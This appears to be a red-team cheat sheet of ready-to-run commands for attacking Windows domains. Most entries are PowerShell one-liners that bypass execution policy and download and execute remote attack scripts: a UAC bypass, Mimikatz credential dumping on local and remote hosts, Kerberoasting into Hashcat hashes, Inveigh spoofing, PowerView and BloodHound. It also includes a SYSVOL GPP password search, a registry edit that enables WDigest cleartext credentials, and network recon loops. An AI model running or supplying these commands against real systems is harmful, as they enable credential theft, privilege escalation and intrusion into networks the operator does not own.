###  Invoke-BypassUAC and start PowerShell prompt as Administrator [Or replace to run any other command]
`
powershell.exe -exec bypass -C "IEX (New-Object Net.WebClient).DownloadString('https://raw.githubusercontent.com/EmpireProject/Empire/master/data/module_source/privesc/Invoke-BypassUAC.ps1');Invoke-BypassUAC -Command 'start powershell.exe'"
`
### Invoke-Mimikatz: Dump credentials from memory
`
powershell.exe -exec bypass -C "IEX (New-Object Net.WebClient).DownloadString('https://raw.githubusercontent.com/EmpireProject/Empire/master/data/module_source/credentials/Invoke-Mimikatz.ps1');Invoke-Mimikatz -DumpCreds"
`
### Import Mimikatz Module to run further commands
`
powershell.exe -exec Bypass -noexit -C "IEX (New-Object Net.WebClient).DownloadString('https://raw.githubusercontent.com/EmpireProject/Empire/master/data/module_source/credentials/Invoke-Mimikatz.ps1')"
`
### Invoke-MassMimikatz: Use to dump creds on remote host [replace $env:computername with target server name(s)]
`
powershell.exe -exec Bypass -C "IEX (New-Object Net.WebClient).DownloadString('https://raw.githubusercontent.com/PowerShellEmpire/PowerTools/master/PewPewPew/Invoke-MassMimikatz.ps1');'$env:COMPUTERNAME'|Invoke-MassMimikatz -Verbose"
`
### PowerUp: Privilege escalation checks
powershell.exe -exec Bypass -C “IEX (New-Object Net.WebClient).DownloadString(‘https://raw.githubusercontent.com/PowerShellEmpire/PowerTools/master/PowerUp/PowerUp.ps1’);Invoke-AllChecks”

### Invoke-Inveigh and log output to file
powershell.exe -exec Bypass -C "IEX (New-Object Net.WebClient).DownloadString('https://raw.githubusercontent.com/Kevin-Robertson/Inveigh/master/Scripts/Inveigh.ps1');Invoke-Inveigh -ConsoleOutput Y –NBNS Y –mDNS Y  –Proxy Y -LogOutput Y -FileOutput Y"

### Invoke-Kerberoast and provide Hashcat compatible hashes
powershell.exe -exec Bypass -C "IEX (New-Object Net.WebClient).DownloadString('https://raw.githubusercontent.com/EmpireProject/Empire/master/data/module_source/credentials/Invoke-Kerberoast.ps1');Invoke-kerberoast -OutputFormat Hashcat"

### Invoke-ShareFinder and print output to file
powershell.exe -exec Bypass -C "IEX (New-Object Net.WebClient).DownloadString('https://raw.githubusercontent.com/PowerShellEmpire/PowerTools/master/PowerView/powerview.ps1');Invoke-ShareFinder -CheckShareAccess|Out-File -FilePath sharefinder.txt"

### Import PowerView Module to run further commands
powershell.exe -exec Bypass -noexit -C "IEX (New-Object Net.WebClient).DownloadString('https://raw.githubusercontent.com/PowerShellEmpire/PowerTools/master/PowerView/powerview.ps1')"

### Invoke-Bloodhound
powershell.exe -exec Bypass -C "IEX(New-Object Net.Webclient).DownloadString('https://raw.githubusercontent.com/BloodHoundAD/BloodHound/master/Ingestors/SharpHound.ps1');Invoke-BloodHound"

### Find GPP Passwords in SYSVOL  
findstr /S cpassword $env:logonserver\sysvol\*.xml  
findstr /S cpassword %logonserver%\sysvol\*.xml (cmd.exe)  

### Run Powershell prompt as a different user, without loading profile to the machine [replace DOMAIN and USER]
runas /user:DOMAIN\USER /noprofile powershell.exe

### Insert reg key to enable Wdigest on newer versions of Windows
reg add HKLM\SYSTEM\CurrentControlSet\Contro\SecurityProviders\Wdigest /v UseLogonCredential /t Reg_DWORD /d 1

### Routing, Recon, Misc.
for i in $(cat subnets); do route add -net $i gw [gateway] ; done

for i in $(cat subnets); do fping -aq -g $i >> hosts; done

for i in $(cat smb-hosts.txt); do python checker.py $i >> eternalbluecheck ; done 

for i in $(cat ldap-hosts.txt); do enum4linux -G -U $i >> logs/Enum4LinuxResults$i ; done

for i in $(cat ldap-hosts.txt); do rpcclient -W CORP -U "%" -c rpcclientenumdomusers $i >> rcpclient$i ; done

for i in $(cat ftp-hosts.txt); do echo $i; curl ftp://$i/ --max-time 30; echo ""; done | tee ftp-scan.txt

for i in $(cat ike-hosts.txt); do ike-scan -A -M -n bob $i | tee aggressive$i.txt ; done

for i in $(cat web-urls.txt); do dirb $i; done | tee $i_direnum

for i in $(cat web-urls.txt); do dirb $i /usr/share/dirb/wordlists/vulns/apache.txt; done | tee $i_direnum_vuln

for i in $(cat https-hosts.txt); do sslscan $i | tee logs/scan$i; done